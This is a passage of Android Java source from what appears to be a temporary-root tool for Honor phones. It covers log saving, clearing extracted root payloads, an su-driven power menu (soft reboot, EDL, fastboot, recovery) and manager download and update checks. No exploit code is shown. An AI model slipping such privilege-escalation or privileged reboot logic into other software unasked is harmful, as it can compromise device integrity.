            return "/sdcard/Download/DSH-Go/logs";
        }
        if ("custom".equals(logLocation())) {
            Uri uri = logTreeUri();
            if (uri != null) return treeUriToPath(uri);
            return tr("未选择文件夹", "No folder selected");
        }
        return appLogDir().getAbsolutePath();
    }

    private Uri logTreeUri() {
        String value = getSharedPreferences("temp_root", Context.MODE_PRIVATE)
                .getString("log_tree_uri", "");
        if (value == null || value.isEmpty()) return null;
        try {
            return Uri.parse(value);
        } catch (Throwable t) {
            return null;
        }
    }

    private static String treeUriToPath(Uri treeUri) {
        try {
            String id = DocumentsContract.getTreeDocumentId(treeUri);
            if (id.startsWith("primary:")) {
                return "/storage/emulated/0/" + id.substring("primary:".length());
            }
            if (id.startsWith("raw:")) return id.substring("raw:".length());
            return id;
        } catch (Throwable t) {
            return treeUri.toString();
        }
    }

    private void chooseLogDirectory() {
        try {
            Intent picker = new Intent(Intent.ACTION_OPEN_DOCUMENT_TREE);
            picker.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION
                    | Intent.FLAG_GRANT_WRITE_URI_PERMISSION
                    | Intent.FLAG_GRANT_PERSISTABLE_URI_PERMISSION
                    | Intent.FLAG_GRANT_PREFIX_URI_PERMISSION);
            startActivityForResult(picker, REQ_LOG_DIR);
        } catch (Throwable t) {
            showMessageCard("FILES", tr("无法打开目录选择器", "Cannot open folder picker"),
                    String.valueOf(t));
        }
    }

    private void updateSettingsLogPath() {
        if (settingsLogPath != null) {
            settingsLogPath.setText(logPathSummary());
        }
    }

    private String logPathSummary() {
        return currentLogLocationPath()
                + "\n" + tr("点击更改保存位置", "Tap to change the location");
    }

    private File appLogDir() {
        File base = getExternalFilesDir(null);
        return new File(base == null ? getFilesDir() : base, "logs");
    }

    private String logFileName() {
        return "honortemproot-"
                + new SimpleDateFormat("yyyyMMdd-HHmmss", Locale.US).format(new Date())
                + ".txt";
    }

    private String logSnapshot() {
        return "HonorTempRoot " + appVersionLabel() + "\n"
                + "Device: " + deviceName() + "\n"
                + "Kernel: " + currentKernel() + "\n"
                + "--------------------------------\n"
                + (buf.length() == 0 ? tr("暂无日志", "(no logs)") : buf.toString());
    }

    private void shareLogs() {
        String text = logSnapshot();
        Intent send = new Intent(Intent.ACTION_SEND);
        send.setType("text/plain");
        send.putExtra(Intent.EXTRA_SUBJECT, "HonorTempRoot " + appVersionLabel());
        send.putExtra(Intent.EXTRA_TEXT, text);
        try {
            startActivity(Intent.createChooser(send, tr("发送日志", "Share logs")));
        } catch (Throwable t) {
            showMessageCard("LOGS", tr("发送失败", "Share failed"), String.valueOf(t));
        }
    }

    private boolean saveLogFile(String location) {
        String text = logSnapshot();
        String name = logFileName();
        try {
            if ("download".equals(location)) {
                ContentValues cv = new ContentValues();
                cv.put(MediaStore.MediaColumns.DISPLAY_NAME, name);
                cv.put(MediaStore.MediaColumns.MIME_TYPE, "text/plain");
                cv.put(MediaStore.MediaColumns.RELATIVE_PATH,
                        Environment.DIRECTORY_DOWNLOADS + "/DSH-Go/logs");
                Uri uri = getContentResolver().insert(
                        MediaStore.Downloads.EXTERNAL_CONTENT_URI, cv);
                if (uri == null) throw new IllegalStateException("MediaStore insert failed");
                OutputStream out = getContentResolver().openOutputStream(uri);
                if (out == null) throw new IllegalStateException("openOutputStream failed");
                try {
                    out.write(text.getBytes(StandardCharsets.UTF_8));
                } finally {
                    out.close();
                }
                Toast.makeText(this, tr("日志已保存到 DSH-Go/logs", "Log saved to DSH-Go/logs"),
                        Toast.LENGTH_LONG).show();
            } else if ("custom".equals(location)) {
                Uri tree = logTreeUri();
                if (tree == null) {
                    throw new IllegalStateException(tr(
                            "还没有选择自定义目录", "No custom folder selected"));
                }
                Uri parent = DocumentsContract.buildDocumentUriUsingTree(
                        tree, DocumentsContract.getTreeDocumentId(tree));
                Uri document = DocumentsContract.createDocument(
                        getContentResolver(), parent, "text/plain", name);
                if (document == null) {
                    throw new IllegalStateException("DocumentsContract.createDocument failed");
                }
                OutputStream out = getContentResolver().openOutputStream(document, "w");
                if (out == null) {
                    throw new IllegalStateException("openOutputStream failed");
                }
                try {
                    out.write(text.getBytes(StandardCharsets.UTF_8));
                } finally {
                    out.close();
                }
                Toast.makeText(this, tr("日志已保存：", "Log saved: ")
                                + currentLogLocationPath(),
                        Toast.LENGTH_LONG).show();
            } else {
                File dir = appLogDir();
                if (!dir.exists() && !dir.mkdirs()) {
                    throw new IllegalStateException("mkdir " + dir);
                }
                File file = new File(dir, name);
                FileOutputStream out = new FileOutputStream(file);
                try {
                    out.write(text.getBytes(StandardCharsets.UTF_8));
                } finally {
                    out.close();
                }
                Toast.makeText(this, tr("日志已保存：", "Log saved: ") + file.getAbsolutePath(),
                        Toast.LENGTH_LONG).show();
            }
            return true;
        } catch (Throwable t) {
            showMessageCard("LOGS", tr("保存日志失败", "Failed to save log"),
                    String.valueOf(t));
            return false;
        }
    }

    private void showLogLocationDialog() {
        final String loc = logLocation();
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addPathBlock(content, tr("当前路径", "Current path"), currentLogLocationPath());

        addLogLocationRow(content, tr("应用日志目录", "App log directory"),
                appLogDir().getAbsolutePath(), "app".equals(loc),
                new View.OnClickListener() {
                    public void onClick(View v) {
                        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                                .putString("log_location", "app").apply();
                        if (holder[0] != null) holder[0].dismiss();
                        updateSettingsLogPath();
                        saveLogFile("app");
                    }
                });
        addLogLocationRow(content, tr("DSH-Go 日志目录", "DSH-Go log directory"),
                "/sdcard/Download/DSH-Go/logs", "download".equals(loc),
                new View.OnClickListener() {
                    public void onClick(View v) {
                        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                                .putString("log_location", "download").apply();
                        if (holder[0] != null) holder[0].dismiss();
                        updateSettingsLogPath();
                        saveLogFile("download");
                    }
                });
        if (logTreeUri() != null) {
            addLogLocationRow(content, tr("自定义目录", "Custom directory"),
                    treeUriToPath(logTreeUri()), "custom".equals(loc),
                    new View.OnClickListener() {
                        public void onClick(View v) {
                            getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                                    .putString("log_location", "custom").apply();
                            if (holder[0] != null) holder[0].dismiss();
                            updateSettingsLogPath();
                            saveLogFile("custom");
                        }
                    });
        }
        addLogLocationRow(content, tr("＋ 选择其他位置…", "＋ Choose another location…"),
                tr("打开系统目录选择器", "Open the system folder picker"), false,
                new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        chooseLogDirectory();
                    }
                });

        showCardDialog("FILES", tr("日志保存位置", "Log save location"),
                tr("选择日志写入目录", "Choose where logs are written"),
                content, tr("选择后立即保存当前日志", "Apply immediately"),
                tr("取消", "Cancel"), holder, null, 0.66f);
    }

    private void addLogLocationRow(LinearLayout parent, String title, String subtitle,
                                   boolean selected, View.OnClickListener click) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.VERTICAL);
        row.setBackground(rounded(selected ? C_ROW_CURRENT : C_ROW,
                selected ? C_ACCENT_DIM : C_STROKE, 14));
        int p = dp(14);
        row.setPadding(p, p, p, p);
        row.setClickable(true);
        row.setFocusable(true);

        TextView t = new TextView(this);
        t.setText(title + (selected ? "  ✓" : ""));
        t.setTextColor(selected ? C_ACCENT : C_TEXT);
        t.setTextSize(14);
        t.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        row.addView(t);

        TextView s = new TextView(this);
        s.setText(subtitle);
        s.setTextColor(C_MUTED);
        s.setTextSize(10);
        s.setTypeface(Typeface.MONOSPACE);
        s.setLineSpacing(0f, 1.15f);
        s.setPadding(0, dp(3), 0, 0);
        row.addView(s);

        row.setOnClickListener(click);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = dp(8);
        parent.addView(row, lp);
    }

    private void confirmClearCache() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, tr(
                "将删除 APP 缓存和已解压的提权载荷，不会删除日志、适配资料或用户文件。",
                "App cache and extracted root payloads will be removed. "
                        + "Logs, adapt files, and user files are kept."),
                C_WARN);
        addCardButtonPair(content, holder, tr("取消", "Cancel"), null,
                tr("清除", "Clear"), new Runnable() {
                    public void run() {
                        clearCacheNow();
                    }
                });
        showCardDialog("CACHE", tr("清除缓存", "Clear cache"),
                tr("缓存与已解压载荷", "Cache and extracted payloads"),
                content, "", null, holder, null, 0.50f);
    }

    private void clearCacheNow() {
        deleteRecursive(getCacheDir());
        deleteRecursive(getExternalCacheDir());
        File ext = getExternalFilesDir(null);
        if (ext != null) {
            deleteRecursive(new File(ext, "bin"));
            deleteRecursive(new File(ext, "bin53361"));
            deleteRecursive(new File(ext, "bin98260"));
        }
        append("\n[*] " + tr("已清除缓存", "Cache cleared") + "\n");
        Toast.makeText(this, tr("已清除缓存", "Cache cleared"), Toast.LENGTH_SHORT).show();
    }

    private static void deleteRecursive(File f) {
        if (f == null || !f.exists()) return;
        if (f.isDirectory()) {
            File[] children = f.listFiles();
            if (children != null) for (File c : children) deleteRecursive(c);
        }
        try { f.delete(); } catch (Throwable ignored) {}
    }

    private void showPowerMenu() {
        final String[] labels = new String[]{
                tr("关机", "Power off"),
                tr("重启", "Reboot"),
                tr("软重启（保留临时 root）", "Soft reboot (keep temporary root)"),
                tr("关闭屏幕", "Turn screen off"),
                tr("重启至恢复模式", "Reboot to recovery"),
                tr("重启至 FastbootD", "Reboot to FastbootD"),
                tr("重启至 Bootloader / Fastboot", "Reboot to bootloader / Fastboot"),
                tr("重启至 EDL 9008", "Reboot to EDL 9008"),
                tr("重启至 Download 模式", "Reboot to Download mode")
        };
        final String[] subtitles = new String[]{
                tr("关闭手机，临时 root 会失效", "Power off; temporary root is lost"),
                tr("重新启动手机", "Restart the phone"),
                tr("只重启 Android 用户空间，内核与临时 root 保留",
                        "Restart Android userspace only; kernel and temporary root are kept"),
                tr("只关闭屏幕，进程继续运行", "Turn off the screen while processes keep running"),
                tr("进入 Recovery，临时 root 会失效", "Enter recovery; temporary root is lost"),
                tr("用户空间 FastbootD，临时 root 会失效",
                        "Userspace FastbootD; temporary root is lost"),
                tr("引导加载器 Fastboot / Bootloader，临时 root 会失效",
                        "Bootloader Fastboot; temporary root is lost"),
                tr("高通 9008 刷写模式，设备屏幕会黑屏",
                        "Qualcomm 9008 flashing mode; the screen goes black"),
                tr("部分荣耀固件支持的 Download 模式",
                        "Download mode on supported Honor firmware")
        };
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        for (int i = 0; i < labels.length; i++) {
            final int which = i;
            addSelectorRow(content, false, labels[i], subtitles[i],
                    C_MUTED, null, C_MUTED, "",
                    new View.OnClickListener() {
                        public void onClick(View v) {
                            if (holder[0] != null) holder[0].dismiss();
                            confirmPowerAction(which);
                        }
                    });
        }
        showChoiceDialog("POWER", tr("电源", "Power"),
                tr("选择电源操作", "Choose a power action"),
                content, tr("取消", "Cancel"), holder, null);
    }

    private void confirmPowerAction(final int which) {
        String title;
        String message;
        final String cmd;
        switch (which) {
            case 0:
                title = tr("关机", "Power off");
                message = tr("将关闭手机；临时 root 和本次开机的内核模块状态会丢失。确认继续？",
                        "The phone will power off. Temporary root and the current boot's kernel module state will be lost. Continue?");
                cmd = "svc power shutdown";
                break;
            case 1:
                title = tr("重启", "Reboot");
                message = tr("将重启手机；临时 root 会失效。确认继续？",
                        "The phone will reboot. Temporary root will be lost. Continue?");
                cmd = "svc power reboot";
                break;
            case 2:
                title = tr("软重启", "Soft reboot");
                message = tr("软重启只重启 Android 用户空间，不卸载内核模块，临时 root 会保留。\n\n"
                                + "HOneClick 125 提权成功后，如管理器提示需要软重启，请使用此功能，"
                                + "不要选择普通“重启”。确认继续？",
                        "A soft reboot restarts Android userspace without unloading the kernel module, "
                                + "so temporary root is kept.\n\n"
                                + "After HOneClick 125, use this when the manager asks for a soft "
                                + "reboot; do not use the normal Reboot option. Continue?");
                cmd = SOFT_REBOOT_CMD;
                break;
            case 3:
                title = tr("关闭屏幕", "Turn screen off");
                message = tr("只关闭屏幕，不会结束当前进程。确认继续？",
                        "Only the screen will be turned off. Running processes stay alive. Continue?");
                cmd = "input keyevent 223";
                break;
            case 4:
                title = tr("重启至恢复模式", "Reboot to recovery");
                message = tr("将重启到 Recovery；临时 root 会失效。确认继续？",
                        "The phone will reboot to recovery. Temporary root will be lost. Continue?");
                cmd = "svc power reboot recovery";
                break;
            case 5:
                title = tr("重启至 FastbootD", "Reboot to FastbootD");
                message = tr("将重启到 FastbootD（用户空间 Fastboot）；临时 root 会失效。\n\n"
                                + "需要设备固件支持；不支持时可能进入 Bootloader 或普通重启。确认继续？",
                        "The phone will reboot to userspace FastbootD; temporary root will be lost.\n\n"
                                + "Requires firmware support; otherwise it may enter Bootloader or "
                                + "reboot normally. Continue?");
                cmd = "svc power reboot fastboot";
                break;
            case 6:
                title = tr("重启至 Bootloader / Fastboot", "Reboot to bootloader / Fastboot");
                message = tr("将重启到引导加载器 Fastboot / Bootloader；临时 root 会失效。确认继续？",
                        "The phone will reboot to the bootloader; temporary root will be lost. Continue?");
                cmd = "svc power reboot bootloader";
                break;
            case 7:
                title = tr("重启至 EDL 9008", "Reboot to EDL 9008");
                message = tr("将尝试进入高通 EDL 9008 模式。成功后手机屏幕会黑屏，"
                                + "连接电脑会显示 Qualcomm HS-USB QDLoader 9008；长按电源键可退出。\n\n"
                                + "该命令通常需要 root 且依赖机型和固件支持；不支持时可能普通重启或无效。"
                                + "临时 root 会失效。确认继续？",
                        "This attempts to enter Qualcomm EDL 9008 mode. If it succeeds the screen "
                                + "goes black and a computer sees Qualcomm HS-USB QDLoader 9008; hold "
                                + "Power to exit.\n\nUsually requires root and device/firmware support; "
                                + "otherwise it may reboot normally or do nothing. Temporary root is lost. "
                                + "Continue?");
                cmd = "svc power reboot edl";
                break;
            default:
                title = tr("重启至 Download 模式", "Reboot to Download mode");
                message = tr("将尝试重启到 Download 模式；临时 root 会失效。\n\n"
                                + "仅部分荣耀固件支持该目标，可能无效或普通重启。确认继续？",
                        "This attempts to reboot to Download mode; temporary root will be lost.\n\n"
                                + "Only some Honor firmware supports this target; it may do nothing "
                                + "or reboot normally. Continue?");
                cmd = "svc power reboot download";
                break;
        }
        final String actionTitle = title;
        final String actionCmd = cmd;
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, message, C_WARN);
        addCardButtonPair(content, holder, tr("取消", "Cancel"), null,
                tr("执行", "Run"), new Runnable() {
                    public void run() {
                        executePowerAction(actionCmd, actionTitle);
                    }
                });
        showCardDialog("POWER", actionTitle, "", content, "", null,
                holder, null, 0.50f);
    }

    private void executePowerAction(final String cmd, final String title) {
        final boolean shellReady = Shell.ready();
        final boolean shizukuReady = Shz.ready();
        final boolean localAdbReady = LocalAdb.isConnected();
        final boolean rootActive = isRootActiveNow();
        if (!shellReady && !shizukuReady && !localAdbReady && !rootActive) {
            if (Shz.pingOK() && !Shz.permGranted()) {
                pendingPowerCmd = cmd;
                pendingPowerTitle = title;
                append("[*] 请求 Shizuku 授权以执行电源操作\n");
                setStatus("状态：等待 Shizuku 授权后执行…", "#D8B36C");
                Shz.requestPermission(REQ);
                return;
            }
            if (cmd.contains("reboot")) {
                showMessageCard("POWER", tr("无法自动重启", "Cannot reboot automatically"),
                        tr("当前没有可用的 Shizuku、无线调试或本地 ADB 通道，无法自动重启。\n\n"
                                        + "请长按手机电源键手动重启；或先连接 Shizuku / 无线调试后再试。",
                                "No usable Shizuku, wireless debugging, or local ADB channel is "
                                        + "available, so the phone cannot reboot automatically.\n\n"
                                        + "Hold the power button to reboot manually, or connect "
                                        + "Shizuku / wireless debugging and try again."));
            } else {
                showMessageCard("POWER", tr("无法执行", "Cannot run"),
                        tr("请先连接 Shizuku 或无线调试。",
                                "Connect Shizuku or wireless debugging first."));
            }
            return;
        }
        append("\n--- " + title + " ---\n");
        new Thread(new Runnable() {
            public void run() {
                try {
                    String full = "su -c '" + cmd + "' 2>/dev/null || " + cmd;
                    String out;
                    if (shellReady) {
                        out = Shell.exec(full);
                    } else if (shizukuReady) {
                        out = Shz.exec(full);
                    } else if (localAdbReady) {
                        out = LocalAdb.exec(full);
                    } else {
                        out = directSuPower(cmd);
                    }
                    append(firstLine(out) + "\n");
                } catch (Throwable t) {
                    append("[-] " + title + ": " + t + "\n");
                }
            }
        }).start();
    }

    private boolean isRootActiveNow() {
        String boot = readBootId();
        return !boot.isEmpty() && boot.equals(getSharedPreferences("temp_root",
                Context.MODE_PRIVATE).getString("root_success_boot", ""));
    }

    private String directSuPower(String cmd) throws Exception {
        Process p = new ProcessBuilder("su", "-c", cmd)
                .redirectErrorStream(true).start();
        StringBuilder sb = new StringBuilder();
        BufferedReader r = new BufferedReader(new InputStreamReader(
                p.getInputStream(), "UTF-8"));
        try {
            String line;
            while ((line = r.readLine()) != null) sb.append(line).append("\n");
        } finally {
            try { r.close(); } catch (Throwable ignored) {}
        }
        p.waitFor(15, TimeUnit.SECONDS);
        return sb.toString();
    }

    private LinearLayout.LayoutParams dialogButtonParams() {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(8);
        return lp;
    }

    private String packageInstallSummary(String pkg) {
        try {
            PackageManager pm = getPackageManager();
            PackageInfo pi = pm.getPackageInfo(pkg, 0);
            String label;
            try {
                label = String.valueOf(pm.getApplicationLabel(pm.getApplicationInfo(pkg, 0)));
            } catch (Throwable t) {
                label = pkg;
            }
            return tr("已安装：", "Installed: ") + label + " "
                    + (pi.versionName == null ? "" : pi.versionName);
        } catch (Throwable t) {
            return tr("未安装", "Not installed");
        }
    }

    private void showRuntimeDownloadsDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, tr(
                "Shizuku 与 Shizuku-Next 使用同一个包名，安装前需要先卸载另一个。\n"
                        + "管理器下载会打开对应的官方发布页；已安装的软件也保留下载/更新入口。",
                "Shizuku and Shizuku-Next share the same package name; uninstall one before "
                        + "installing the other.\nManager buttons open the official release "
                        + "pages; installed apps still keep a download/update entry."),
                C_MUTED);
        Button srcBtn = makeButton(tr("换源：", "Source: ")
                + Sources.sourceLabel(this) + tr("（点击切换）", " (tap to switch)"),
                C_BTN, C_TEXT);
        content.addView(srcBtn, dialogButtonParams());
        srcBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { showSourceDialog(); }
        });
        addCallout(content, tr(
                "第三方软件（Shizuku/KernelSU/SukiSU 等）都托管在 GitHub；"
                        + "选择码云或国内加速镜像时，这些链接会自动走国内代理。",
                "Third-party apps live on GitHub; with Gitee or mirror selected these "
                        + "links go through the China proxy."),
                C_MUTED);

        String shizukuStatus = packageInstallSummary("moe.shizuku.privileged.api");
        addDownloadEntry(content, tr("Shizuku（官方）", "Shizuku (official)"),
                "moe.shizuku.privileged.api",
                shizukuStatus, SHIZUKU_URL);
        addDownloadEntry(content, tr("Shizuku-Next（分支）", "Shizuku-Next (fork)"),
                "moe.shizuku.privileged.api",
                shizukuStatus + tr("（与 Shizuku 同包名）", " (same package as Shizuku)"),
                SHIZUKU_NEXT_URL);

        for (ManagerInfo m : managers) {
            addDownloadEntry(content, m.name, m.pkg,
                    m.installed ? tr("已安装：", "Installed: ") + m.name + " " + m.version
                            : tr("未安装", "Not installed"),
                    m.url);
        }

        showCardDialog("TOOLS", tr("运行软件下载", "Runtime tools download"),
                tr("Shizuku 与 KernelSU 系管理器", "Shizuku and KernelSU-family managers"),
                content, "", tr("关闭", "Close"), holder, null, 0.68f);
    }

    private void addDownloadEntry(LinearLayout parent, String name, String pkg,
                                  String status, String url) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setBackground(rounded(C_ROW, C_STROKE, 14));
        int p = dp(12);
        row.setPadding(p, p, p, p);

        LinearLayout textCol = new LinearLayout(this);
        textCol.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams tclp = new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        textCol.setLayoutParams(tclp);
        TextView title = new TextView(this);
        title.setText(name);
        title.setTextColor(C_TEXT);
        title.setTextSize(13);
        title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        textCol.addView(title);
        TextView meta = new TextView(this);
        meta.setText(pkg + "\n" + status);
        meta.setTextColor(C_MUTED);
        meta.setTextSize(10);
        meta.setLineSpacing(0f, 1.15f);
        meta.setPadding(0, dp(2), 0, 0);
        textCol.addView(meta);
        row.addView(textCol);

        Button download = makeButton(tr("下载", "Download"), C_BTN, C_TEXT);
        download.setTextSize(12);
        download.setPadding(dp(12), dp(8), dp(12), dp(8));
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        dlp.leftMargin = dp(8);
        row.addView(download, dlp);
        download.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                openDownloadUrl(Sources.thirdPartyUrl(MainActivity.this, url), name);
            }
        });

        LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        rlp.topMargin = dp(8);
        parent.addView(row, rlp);
    }

    private void openDownloadUrl(String url, String name) {
        try {
            Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
            append("[*] 已打开 " + name + " 下载页\n");
        } catch (Throwable t) {
            showMessageCard("TOOLS", tr("无法打开下载页", "Cannot open download page"),
                    tr("请手动在浏览器打开：", "Open this URL manually: ") + "\n\n" + url);
        }
    }

    private void checkForUpdate() {
        final String current;
        try {
            PackageInfo pi = getPackageManager().getPackageInfo(getPackageName(), 0);
            current = pi.versionName == null ? "0" : pi.versionName;
        } catch (Throwable t) {
            showMessageCard("UPDATE", tr("检查更新失败", "Update check failed"),
                    tr("无法读取当前版本。", "Cannot read the current version."));
            return;
        }
        Toast.makeText(this, "正在检查更新（" + Sources.sourceLabel(this) + "）…",
                Toast.LENGTH_SHORT).show();
        new Thread(new Runnable() {
            public void run() {
                String tag = null, name = null, error = null;
                int used = Sources.source(MainActivity.this);
                // 1) version.json: selected source first, then the others.
                for (int src : Sources.tryOrder(MainActivity.this)) {
                    try {
                        String json = httpGet(Sources.rawUrlFor(src, "version.json",
                                MainActivity.this), 9000);
                        JSONObject obj = new JSONObject(json);
                        String v = obj.optString("tag", obj.optString("version", ""));
                        if (!v.isEmpty()) {
                            tag = v.startsWith("v") ? v : ("v" + v);
                            name = obj.optString("name", tag);
                            used = src;
                            break;
                        }
                    } catch (Throwable ignored) {}
                }
                // 2) GitHub API fallback.
                if (tag == null) {
                    try {
                        String json = httpGet("https://api.github.com/repos/"
                                + Sources.GITHUB_REPO + "/releases/latest", 9000);
                        JSONObject obj = new JSONObject(json);
                        tag = obj.optString("tag_name", "");
                        name = obj.optString("name", tag);
                        used = Sources.SRC_GITHUB;
                    } catch (Throwable t) {
                        error = String.valueOf(t);
                    }
                }
                // 3) Gitee API v5 fallback.
                if (tag == null || tag.isEmpty()) {
                    try {
                        String json = httpGet("https://gitee.com/api/v5/repos/"
                                + Sources.giteeRepo(MainActivity.this) + "/releases/latest", 9000);
                        JSONObject obj = new JSONObject(json);
                        tag = obj.optString("tag_name", "");
                        name = obj.optString("name", tag);
                        if (tag != null && !tag.isEmpty()) {
                            used = Sources.SRC_GITEE;
                            error = null;
                        }
                    } catch (Throwable t) {
                        if (error == null) error = String.valueOf(t);
                    }
                }
                final String fTag = tag == null ? "" : tag;
                final String fName = name == null ? fTag : name;
                final String fErr = fTag.isEmpty()
                        ? (error == null ? "无可用下载源" : error) : null;
                final int fUsed = used;
                final String cur = current;
                ui.post(new Runnable() {
                    public void run() {
                        boolean newer = fErr == null && isNewerVersion(fTag, cur);
                        showUpdateResult(newer, fTag, fName, fUsed, cur, fErr);
                    }
                });
            }
        }).start();
    }

    private static String httpGet(String url, int timeoutMs) throws Exception {
        HttpURLConnection conn = null;
        BufferedReader br = null;
        try {
            conn = (HttpURLConnection) new URL(url).openConnection();
            conn.setConnectTimeout(timeoutMs);
            conn.setReadTimeout(timeoutMs);
            conn.setInstanceFollowRedirects(true);
            conn.setRequestProperty("Accept", "application/json");
            conn.setRequestProperty("User-Agent", "HonorTempRoot/" + Build.VERSION.SDK_INT);
            int code = conn.getResponseCode();
            if (code != 200) throw new IllegalStateException("HTTP " + code);
            br = new BufferedReader(new InputStreamReader(conn.getInputStream(), "UTF-8"));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
            return sb.toString();
        } finally {
            try { if (br != null) br.close(); } catch (Throwable ignored) {}
            if (conn != null) conn.disconnect();
        }
    }

    private static boolean isNewerVersion(String remote, String current) {
        int[] a = versionParts(remote);
        int[] b = versionParts(current);
        int n = Math.max(a.length, b.length);
        for (int i = 0; i < n; i++) {
            int x = i < a.length ? a[i] : 0;
            int y = i < b.length ? b[i] : 0;
            if (x != y) return x > y;
        }
        return false;
    }

    private static int[] versionParts(String s) {
        if (s == null) s = "";
        s = s.replaceFirst("^[^0-9]*", "");
        String[] parts = s.split("[^0-9]+");
        int[] out = new int[parts.length];
        for (int i = 0; i < parts.length; i++) {
            try {
                out[i] = parts[i].isEmpty() ? 0 : Integer.parseInt(parts[i]);
            } catch (Throwable t) {
                out[i] = 0;
            }
        }
        return out;
    }

    private void showUpdateResult(boolean newer, final String tag, String releaseName,
                                  int usedSource, String current, String error) {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        Button sourceBtn = makeButton(tr("换源：", "Source: ")
                + Sources.sourceLabel(this) + tr("（点击切换）", " (tap to switch)"),
                C_BTN, C_TEXT);
        content.addView(sourceBtn, dialogButtonParams());
        sourceBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { showSourceDialog(); }
        });
        if (error != null) {
            addCallout(content, tr("无法连接更新服务：", "Cannot reach update service: ")
                    + error, C_RED);
            addPair(content, tr("当前版本", "Current version"), current, C_TEXT);
            addCallout(content, tr("国内网络建议在“换源”中切换到码云 Gitee 或国内加速镜像。",
                    "In mainland China, switch the download source to Gitee or the CN mirror."),
                    C_WARN);
            Button giteeBtn = makeButton(tr("码云 Gitee 仓库：", "Gitee repo: ")
                    + Sources.giteeRepo(this), C_BTN, C_TEXT);
            content.addView(giteeBtn, dialogButtonParams());
            giteeBtn.setOnClickListener(new View.OnClickListener() {
                public void onClick(View v) {
                    openDownloadUrl(Sources.giteeRepoUrl(MainActivity.this), "码云 Gitee 仓库");
                }
            });
            showCardDialog("UPDATE", tr("检查更新失败", "Update check failed"),
                    "", content, "", tr("关闭", "Close"), holder, null, 0.55f);
            return;
        }
        addPair(content, tr("当前版本", "Current version"), current, C_TEXT);
        if (newer) {
            addPair(content, tr("最新版本", "Latest version"), tag, C_ACCENT);
            addPair(content, tr("更新源", "Update source"),
                    Sources.sourceLabelFor(usedSource), C_MUTED);
            if (releaseName != null && !releaseName.isEmpty()) {
                addCallout(content, releaseName, C_MUTED);
            }
            Button ghBtn = makeButton(tr("GitHub 发行版", "GitHub release"), C_BTN, C_TEXT);
            content.addView(ghBtn, dialogButtonParams());
            ghBtn.setOnClickListener(new View.OnClickListener() {
                public void onClick(View v) {
                    openDownloadUrl(Sources.githubReleasePageUrl(tag), "GitHub 发行版");
                }
            });
            Button giteeBtn = makeButton(tr("码云 Gitee 发行版", "Gitee release"), C_BTN, C_TEXT);
            content.addView(giteeBtn, dialogButtonParams());
            giteeBtn.setOnClickListener(new View.OnClickListener() {
                public void onClick(View v) {
                    openDownloadUrl(Sources.giteeReleasePageUrl(MainActivity.this, tag),
                            "码云 Gitee 发行版");
                }
            });
            showCardDialog("UPDATE", tr("发现新版本", "Update available"),
                    tag, content, "", tr("下载更新", "Download"), holder,
                    new Runnable() {
                        public void run() {
                            openDownloadUrl(Sources.releasePageUrl(MainActivity.this, tag),
                                    "软件更新");
                        }
                    }, 0.55f);
        } else {
            addPair(content, tr("最新发布", "Latest release"),
                    (tag == null || tag.isEmpty()) ? "—" : tag, C_MUTED);
            addPair(content, tr("更新源", "Update source"),
                    Sources.sourceLabelFor(usedSource), C_MUTED);
            Button giteeBtn = makeButton(tr("码云 Gitee 仓库：", "Gitee repo: ")
                    + Sources.giteeRepo(this), C_BTN, C_TEXT);
            content.addView(giteeBtn, dialogButtonParams());
            giteeBtn.setOnClickListener(new View.OnClickListener() {
                public void onClick(View v) {
